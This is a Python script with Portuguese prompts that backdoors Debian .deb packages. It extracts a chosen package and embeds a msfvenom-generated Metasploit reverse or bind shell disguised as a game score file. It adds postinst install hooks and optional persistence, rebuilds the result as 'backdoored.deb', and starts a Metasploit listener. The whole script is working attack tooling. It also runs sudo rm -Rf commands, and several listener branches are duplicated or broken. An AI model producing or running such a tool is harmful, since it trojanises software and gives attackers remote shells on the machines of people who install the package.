#!/usr/bin/env python
# -*- coding: utf-8 -*-
#
# IMPORT'S
from os import system

#
# COLOR'S
BLUE = "\33[94m"
RED = "\033[91m"
WHITE = "\33[97m"
YELLOW = "\33[93m"
GREEN = "\033[1;32m"
END = "\033[0m"


#
def debinjection():
    while True:
        system("clear")
        banner_deb = """
	 ___        _           _   _                    _      _     
	|_ _|_ __  (_) ___  ___| |_(_) ___  _ __      __| | ___| |__  
	 | || '_ \ | |/ _ \/ __| __| |/ _ \| '_ \    / _` |/ _ \ '_ \ 
	 | || | | || |  __/ (__| |_| | (_) | | | |  | (_| |  __/ |_) |
	|___|_| |_|/ |\___|\___|\__|_|\___/|_| |_| (_)__,_|\___|_.__/ 
              |__/                                                 
"""

    # Menu
        print(banner_deb)
        system("sudo rm -Rf output && sudo rm -Rf /tmp/evil")
        print("[!] - Injete códigos maliciosos em *.deb's\n")
        print("[-] - Coloque o caminho do arquivo .deb: ")
        arquivo = str(input("=> "))
        print("[-] - LHOST ")
        host = str(input("=> "))
        print("[-] - LPORT ")
        port = str(input("=> "))
        system("sudo mkdir /tmp/evil")
        system(f"sudo cp {arquivo}  /tmp/evil/original.deb")
        system("sudo dpkg -x /tmp/evil/original.deb /tmp/evil/work")
        system("sudo mkdir /tmp/evil/work/DEBIAN")
        system("sudo mkdir /tmp/evil/work/usr/games")

    # Arquitetura
        system('clear')
        print(banner_deb)
        print("\nInsira a arquitetura de destino x86 ou x64: ")
        arch = str(input("=> "))
        if arch == "x64":
            system("sudo rm -rf /tmp/evil/work/DEBIAN/*")
            system(
                "sudo cp -r libs/Linux/Utils/x64/control /tmp/evil/work/DEBIAN/"
            )
            system(
                "sudo cp -r libs/Linux/Utils/x64/postinst /tmp/evil/work/DEBIAN/"
            )
        elif arch == "x86":
            system("sudo rm -rf /tmp/evil/work/DEBIAN/*")
            system(
                "sudo cp -r libs/Linux/Utils/x86/control /tmp/evil/work/DEBIAN/"
            )
            system(
                "sudo cp -r libs/Linux/Utils/x86/postinst /tmp/evil/work/DEBIAN/"
            )
        else:
            print("\nEscolha [x64] ou [x86]")

    # Payload
        system('clear')
        print(banner_deb)
        print(
        """
    - ESCOLHA A PAYLOAD -
[1] metasploit/linux/<arch>/shell/reverse_tcp
[2] metasploit/linux/<arch>/meterpreter/reverse_tcp
[3] metasploit/linux/<arch>/meterpreter/bind_tcp
[4] metasploit/linux/<arch>/shell/bind_tcp
""")
        payload = str(input("=> "))
        if payload == "1":
            system(
                f"sudo msfvenom  -a {arch} --platform linux -p linux/{arch}/shell/reverse_tcp LHOST={host} LPORT={port} -f elf -o /tmp/evil/work/usr/games/freesweep_scores"
            )
        elif payload == "2":
            system(
                f"sudo msfvenom  --platform linux -p linux/{arch}/meterpreter/reverse_tcp LHOST={host} LPORT={port} -f elf -o /tmp/evil/work/usr/games/freesweep_scores"
            )
        elif payload == "3":
            system(
                f"sudo msfvenom  --platform linux -p linux/{arch}/meterpreter/bind_tcp LHOST={host} LPORT={port} -f elf -o /tmp/evil/work/usr/games/freesweep_scores"
            )
        elif payload == "4":
            system(
                f"sudo msfvenom  --platform linux -p linux/{arch}/shell/bind_tcp LHOST={host} LPORT={port} -f elf -o /tmp/evil/work/usr/games/freesweep_scores"
            )
        else:
            print("\nInvalido")
            system("exit")

    # Persistence
        system('clear')
        print(banner_deb)
        persistence = input("Deseja habilitar a persistência??(y/n) : ")
        if persistence.upper() == "Y":
            system("sudo rm -rf /tmp/evil/work/usr/games/kernellog")
            system("sudo cp -r Utils/Persistence/kernellog /tmp/evil/work/usr/games/")

    # makeEvil
        system('clear')
        print(banner_deb)
        system("sudo chmod 755 /tmp/evil/work/DEBIAN/postinst")
        system("cd /tmp/evil/work/DEBIAN && sudo dpkg-deb --build /tmp/evil/work")
        system("sudo rm -Rf output/ && mkdir output")
        system("sudo mv /tmp/evil/work.deb output/backdoored.deb && sudo chmod 755 output/backdoored.deb")
        print("\n O backdoor.deb salvo em: /Malware_Linux/backdoored.deb\n")
        listen = input("Iniciar o ouvinte (msfconsole)? (y/n): ")
        if payload != "3" and payload != "4":
            if listen.upper() == "Y":
                if payload == "1":
                    system("service postgresql start")
                    system(
                        f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD linux/{arch}/shell/reverse_tcp; set LHOST {host}; set LPORT {port}; run"'
                    )
                elif payload == "2":
                    system("service postgresql start")
                    system(
                        f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD linux/{arch}/meterpreter/reverse_tcp; set LHOST {host}; set LPORT {port}; run"'
                    )
                elif payload == "2":
                    system("service postgresql start")
                    system(
                        f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD linux/{arch}/meterpreter/bind_tcp; set LHOST {host}; set LPORT {port}; run"'
                    )
                elif payload == "2":
                    system("service postgresql start")
                    system(
                        f'msfconsole -qx "use exploit/multi/handler; set PAYLOAD linux/{arch}/shell/bind; set LHOST {host}; set LPORT {port}; run"'
                    )
            else:
                back_menu = input("Voltar ao Menu Principal [y/n ] ")
                if back_menu.upper() == 'Y':
                    exit()
                elif back_menu.upper() == 'N':
                    exit()
        else:
            print("\nIniciando o ouvinte Metasploit e um Bom Hacking")
